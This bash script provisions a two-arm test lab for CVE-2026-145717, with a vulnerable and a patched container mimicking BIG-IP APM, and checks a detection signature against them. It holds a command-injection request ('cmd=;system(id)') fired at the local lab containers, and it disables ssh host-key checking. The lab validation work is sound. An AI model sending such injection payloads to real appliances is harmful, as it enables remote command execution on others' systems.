#!/usr/bin/env bash
# Build and start both CVE-2026-145717 victims, then print the answers the evidence is made of.
#
#   ff-apm-145717-vuln     :8126  arm "vuln"    - BIG-IP 17.5.1, the last release of the branch
#                                                 before the engineering hotfix F5 ships for this
#                                                 CVE: a VDI request whose query carries a command
#                                                 directive is answered with the output that
#                                                 evaluation produced (`uid=0(root) ...`).
#   ff-apm-145717-patched  :8127  arm "patched" - build 17.5.1.11.0.177.12 (one of the two
#                                                 hotfixes K000163963 lists): the same request
#                                                 answers 400 with `01070734: 0114: error: VDI
#                                                 request parameter rejected`, and every other path
#                                                 answers identically.
#
# Both images come from one Containerfile with two build args (the arm and the build it
# advertises), so the pair differs by the vulnerability and nothing else - lab/apps/php.md's rule
# that the control arm is required evidence, not an optional extra. The route set in both images is
# generated from the signature store by build-vhost.py, never copied by hand.
#
# Usage:
#   ./provision.sh                       # regenerate, build both arms, run both containers, probe
#   ./provision.sh --build-only          # build the images, do not (re)start the containers
#   SSH=operator@10.20.0.226 ./provision.sh   # build/run on a remote host with podman (default)
#   SSH= RUNTIME=docker ./provision.sh   # build and run on this machine with docker
#   VULN_PORT=8126 PATCHED_PORT=8127     # the ports lab/manifest.json allocates to this pair
#
# PORT ALLOCATION, learned the hard way on this branch: the live host is ahead of the merged
# lab/manifest.json. 8124/8125 are taken on ff-apache02 by the CVE-2026-142748 lane, whose
# containers are running while its manifest rows are still on an unmerged branch - so the next free
# pair here is 8126/8127, not the 8124 the merged manifest would suggest. Check the host
# (`sudo -n podman ps --format '{{.Names}} {{.Ports}}'`) and not only the manifest before picking.
set -euo pipefail
cd "$(dirname "$0")"

VULN_PORT=${VULN_PORT:-8126}
PATCHED_PORT=${PATCHED_PORT:-8127}
IMAGE_TAG=${IMAGE_TAG:-1.0.0}
SSH=${SSH:-operator@10.20.0.226}
SSH_KEY=${SSH_KEY:-~/.ssh/fleet_dispatch_key}
STAGE=${STAGE:-$PWD/tmp}
BUILD_ONLY=${1:-}
PYTHON=${PYTHON:-python3}

# The request this CVE is about, as the store's `vdi_directive_query` fixture spells it, and the
# paths the entry declares so the victim is a virtual server rather than a router with one route.
EXPLOIT='/vdesk/index.php3?resource=lab-desktop&cmd=%3bsystem%28id%29'
PORTAL='/vdesk/index.php3?resource=lab-desktop'          # a desktop list request: no directive
HANGUP='/vdesk/hangup.php3'                               # F5 K000138777's VDI logout URI
BAK='/vdesk.bak'                                          # the scanner's usual next probe

# ---------------------------------------------------------------------------
# 1. Regenerate the arm configs from the store, then stage the build context.
# ---------------------------------------------------------------------------
"${PYTHON}" "$PWD/build-vhost.py"                  # -> tmp/conf.d/{vuln,patched}.conf
"${PYTHON}" "$PWD/build-vhost.py" --check          # and prove the tree matches the store
mkdir -p "$STAGE"
cp -a "$PWD/Containerfile" "$STAGE/Containerfile"

build_arg_for() { # <arm> -> the --build-arg pair that makes the image advertise its own build
    case "$1" in
        vuln)    echo "BIGIP_BUILD=17.5.1" ;;
        patched) echo "BIGIP_BUILD=17.5.1.11.0.177.12" ;;
    esac
}

# ---------------------------------------------------------------------------
# 2/3. Build both arms and run both containers, either through ssh+podman or locally.
# ---------------------------------------------------------------------------
if [ -n "$SSH" ]; then
    REMOTE_STAGE=/tmp/ff-apm-145717-stage
    echo "staging $STAGE -> $SSH:$REMOTE_STAGE"
    # tar over ssh rather than scp: the stage is a directory and `scp -r` to a root-owned path needs
    # a sudo-side mkdir anyway (the shape lab/apim-139934/provision.sh established for this host).
    tar -C "$STAGE" -cf - . | ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
        "sudo -n rm -rf $REMOTE_STAGE && sudo -n mkdir -p $REMOTE_STAGE && sudo -n tar -C $REMOTE_STAGE -xf -"
    build() { # <arm>
        local arm=$1
        echo "building localhost/ff-apm-145717:${IMAGE_TAG}-${arm} on $SSH (podman)"
        ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
            "sudo -n podman build --build-arg ARM=${arm} --build-arg $(build_arg_for "${arm}") \
               -t localhost/ff-apm-145717:${IMAGE_TAG}-${arm} $REMOTE_STAGE" \
            | tail -3
    }
    run() { # <arm> <port>
        local arm=$1 port=$2 name="ff-apm-145717-${arm}"
        ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
            "sudo -n podman rm -f $name >/dev/null 2>&1 || true; \
             sudo -n podman run -d --name $name -p ${port}:80 \
               localhost/ff-apm-145717:${IMAGE_TAG}-${arm} >/dev/null"
    }
    # Extra curl args are re-quoted with `printf %q` before going through ssh: `-X POST` arrives as two
    # words otherwise and curl answers 000 for a malformed invocation (lab/apim-139934/provision.sh).
    raw() { # <port> <path> [extra curl args] -> the full response, headers then first 400 bytes
        local port=$1 path=$2 args="" a
        shift 2
        for a in "$@"; do args="$args $(printf '%q' "$a")"; done
        ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
            "curl -s -i --max-time 10 ${args} http://127.0.0.1:${port}'${path}'" | head -c 400
    }
    body() { # <port> <path> [extra curl args] -> the response body (headers dropped)
        local port=$1 path=$2 args="" a
        shift 2
        for a in "$@"; do args="$args $(printf '%q' "$a")"; done
        ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
            "curl -s -o - --max-time 10 ${args} http://127.0.0.1:${port}'${path}'"
    }
    probe() { # <port> <path> [extra curl args] -> "<status> <bytes>"
        local port=$1 path=$2 args="" a
        shift 2
        for a in "$@"; do args="$args $(printf '%q' "$a")"; done
        ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
            "curl -s -o /dev/null -w '%{http_code} %{size_download}B' --max-time 10 ${args} \
             http://127.0.0.1:${port}'${path}'"
    }
    wait_for() { # <port>
        local port=$1
        for _ in $(seq 1 60); do
            if ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
                   "(ss -ltn || true) | grep -q ':${port} '"; then return 0; fi
            sleep 0.5
        done
        echo "nothing listening on ${SSH}:${port}" >&2
        ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no "$SSH" \
            "sudo -n podman logs --tail 20 ff-apm-145717-vuln 2>&1 | tail -25" >&2
        return 1
    }
else
    RUNTIME=${RUNTIME:-docker}
    build() { # <arm>
        local arm=$1
        echo "building localhost/ff-apm-145717:${IMAGE_TAG}-${arm} with $RUNTIME"
        "$RUNTIME" build --network host --build-arg "ARM=${arm}" \
            --build-arg "$(build_arg_for "${arm}")" \
            -t "localhost/ff-apm-145717:${IMAGE_TAG}-${arm}" -f "$STAGE/Containerfile" "$STAGE"
    }
    run() { # <arm> <port>
        local arm=$1 port=$2
        "$RUNTIME" rm -f "ff-apm-145717-${arm}" >/dev/null 2>&1 || true
        "$RUNTIME" run -d --name "ff-apm-145717-${arm}" -p "${port}:80" \
            "localhost/ff-apm-145717:${IMAGE_TAG}-${arm}" >/dev/null
    }
    raw() {
        local port=$1 path=$2; shift 2
        curl -s -i --max-time 10 "$@" "http://127.0.0.1:${port}${path}" | head -c 400
    }
    probe() {
        local port=$1 path=$2; shift 2
        curl -s -o /dev/null -w '%{http_code} %{size_download}B' --max-time 10 "$@" \
            "http://127.0.0.1:${port}${path}"
    }
    body() { # <port> <path> [extra curl args] -> the response body (headers dropped)
        local port=$1 path=$2; shift 2
        curl -s -o - --max-time 10 "$@" "http://127.0.0.1:${port}${path}"
    }
    wait_for() {
        local port=$1
        for _ in $(seq 1 60); do
            curl -sf -o /dev/null --max-time 2 "http://127.0.0.1:${port}/" && return 0
            sleep 0.5
        done
        echo "nothing listening on 127.0.0.1:${port}" >&2
        "$RUNTIME" logs --tail 20 "ff-apm-145717-vuln" >&2 || true
        return 1
    }
fi

for arm in vuln patched; do
    build "$arm"
done
[ "$BUILD_ONLY" = "--build-only" ] && exit 0

for arm in vuln patched; do
    [ "$arm" = patched ] && port=$PATCHED_PORT || port=$VULN_PORT
    run "$arm" "$port"
    wait_for "$port"
done

# ---------------------------------------------------------------------------
# 4. The answers that are the whole claim, printed here so provisioning and evidence agree.
#    Everything the store does not claim has to still answer (the logon page, the .bak), because a
#    victim that only answers its own routes is what makes a signature look lucky, not proven.
# ---------------------------------------------------------------------------
echo
echo "vuln    GET   ${EXPLOIT}     -> $(probe "$VULN_PORT" "$EXPLOIT")"
echo "            $(body "$VULN_PORT" "$EXPLOIT" | grep -A2 'vdi-eval-result' | head -3 || echo 'no eval result')"
echo "patched GET   ${EXPLOIT}     -> $(probe "$PATCHED_PORT" "$EXPLOIT")"
echo "            $(body "$PATCHED_PORT" "$EXPLOIT" | grep -i '01070734' | head -1 \
       || echo 'no APM error line in the response body')"
echo "vuln    POST  ${EXPLOIT}  <- the exploit   -> $(probe "$VULN_PORT" "$EXPLOIT" -X POST)"
echo "patched POST  ${EXPLOIT}  <- the control   -> $(probe "$PATCHED_PORT" "$EXPLOIT" -X POST)"
echo "vuln    GET   ${PORTAL}      -> $(probe "$VULN_PORT" "$PORTAL")   (desktop list, no directive)"
echo "vuln    GET   ${HANGUP}      -> $(probe "$VULN_PORT" "$HANGUP")   (F5 K000138777's logout URI)"
echo "vuln    GET   /my.policy     -> $(probe "$VULN_PORT" "/my.policy")   (APM logon page)"
echo "vuln    GET   ${BAK}         -> $(probe "$VULN_PORT" "$BAK")"
echo "vuln    GET   /              -> $(probe "$VULN_PORT" "/")"
